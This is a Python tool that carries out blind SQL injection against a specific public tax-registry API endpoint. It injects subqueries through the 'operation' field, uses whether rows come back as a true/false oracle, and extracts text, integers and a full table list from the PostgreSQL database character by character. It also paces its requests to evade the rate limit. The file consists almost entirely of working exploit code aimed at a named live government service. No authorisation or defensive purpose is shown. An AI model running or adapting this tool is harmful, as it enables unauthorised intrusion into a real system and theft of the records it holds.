"""Extract data over the boolean channel of the SearchDataAction injection.

The injected `operation` fragment is evaluated inside the WHERE clause of the
payerseek query, so a subquery can be used as a predicate and its verdict read
from the answer: 209 rows when the condition holds, none when it does not.

That turns the endpoint into a one-bit oracle over arbitrary SQL, and this tool
turns the oracle back into text: the length of a value is found by bisection,
then every character by bisection over its code point.

Usage:
  python3 tools/grp/pg_extract.py "current_database()"
  python3 tools/grp/pg_extract.py --int "count(*) FROM information_schema.tables"
  python3 tools/grp/pg_extract.py --tables          # full inventory, one table per line
"""
import argparse
import json
import subprocess
import sys
import time

URL = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"
GAP = 0.32          # the service allows 5 requests per second
TAIL = "OR '1' ="


def request(op, name="Владимир", unp="100235551", tries=8):
    body = json.dumps({"unp": unp, "name": name, "operation": op}, ensure_ascii=False)
    for _ in range(tries):
        p = subprocess.run(
            ["curl", "-sSk", "-m", "60", "-X", "POST", "-H", "Content-Type: application/json",
             "-d", body, URL],
            capture_output=True,
        )
        raw = p.stdout
        if raw.startswith(b"Too many"):
            time.sleep(2.0)
            continue
        try:
            doc = json.loads(raw)
        except Exception:
            return None
        if doc.get("status") is not None:
            return None            # 400/500 answer, the condition was not evaluated
        rows = doc.get("payerSeeks") or []
        return len(rows) > 0
    return None


def truth(condition, name="Владимир", unp="100235551"):
    """TRUE / FALSE / None when the database refused the condition."""
    return request(f"= 'x' OR ({condition}) {TAIL}", name=name, unp=unp)


def extract_int(expression, name="Владимир", unp="100235551"):
    """Bisect the integer value of a scalar expression."""
    lo, hi = 0, 1
    while truth(f"(SELECT {expression})>={hi}", name, unp) is True:
        lo, hi = hi, hi * 2
        if hi > 1 << 40:
            break
    while lo + 1 < hi:
        mid = (lo + hi) // 2
        verdict = truth(f"(SELECT {expression})>={mid}", name, unp)
        if verdict is None:
            return None
        if verdict:
            lo = mid
        else:
            hi = mid
    return lo


def extract_text(expression, name="Владимир", unp="100235891", max_len=20000):
    """Bisect every character of a text expression."""
    length = extract_int(f"length({expression})", name, unp)
    if length is None:
        return None
    length = min(length, max_len)
    out = []
    for i in range(1, length + 1):
        char = None
        # ASCII range first (7 bisections), then the Cyrillic/Unicode range
        for low, high in ((0, 128), (128, 0x2000), (0x2000, 0x10000)):
            probe = truth(f"(SELECT ascii(substr({expression},{i},1)))>={high}", name, unp)
            if probe is None:
                continue
            if not probe:
                lo, hi = low, high
                while lo + 1 < hi:
                    mid = (lo + hi) // 2
                    verdict = truth(f"(SELECT ascii(substr({expression},{i},1)))>{mid}", name, unp)
                    if verdict is None:
                        break
                    if verdict:
                        lo = mid
                    else:
                        hi = mid
                code = hi
                char = chr(code)
                break
        if char is None:
            return "".join(out) + "?"
        out.append(char)
        if (i % 10) == 0:
            print(f"  ... {i}/{length}: {''.join(out)[-60:]}", file=sys.stderr, flush=True)
    return "".join(out)


def extract_table_list(name="Владимир", unp="100235551"):
    """Every user table of the database, one per line."""
    expr = ("(SELECT string_agg(c.relname, chr(10) ORDER BY c.relname) "
            "FROM pg_catalog.pg_class c JOIN pg_catalog.pg_namespace n ON n.oid=c.relnamespace "
            "WHERE n.nspname NOT IN ('pg_catalog','information_schema') "
            "AND c.relkind IN ('r','v','p','m','f'))")
    return extract_text(expr, name, unp, max_len=8000)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("expression", nargs="?", help="SQL expression returning text")
    ap.add_argument("--int", dest="as_int", help="SQL expression returning an integer")
    ap.add_argument("--tables", action="store_true", help="dump the table inventory")
    ap.add_argument("--name", default="Владимир")
    ap.add_argument("--unp", default="100235551")
    args = ap.parse_args()

    if args.tables:
        text = extract_table_list(args.name, args.unp)
        print(text or "")
        return 0
    if args.as_int:
        value = extract_int(args.as_int, args.name, args.unp)
        print(value)
        return 0
    if args.expression:
        print(extract_text(args.expression, args.name, args.unp) or "")
        return 0
    ap.error("give an expression, --int or --tables")
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
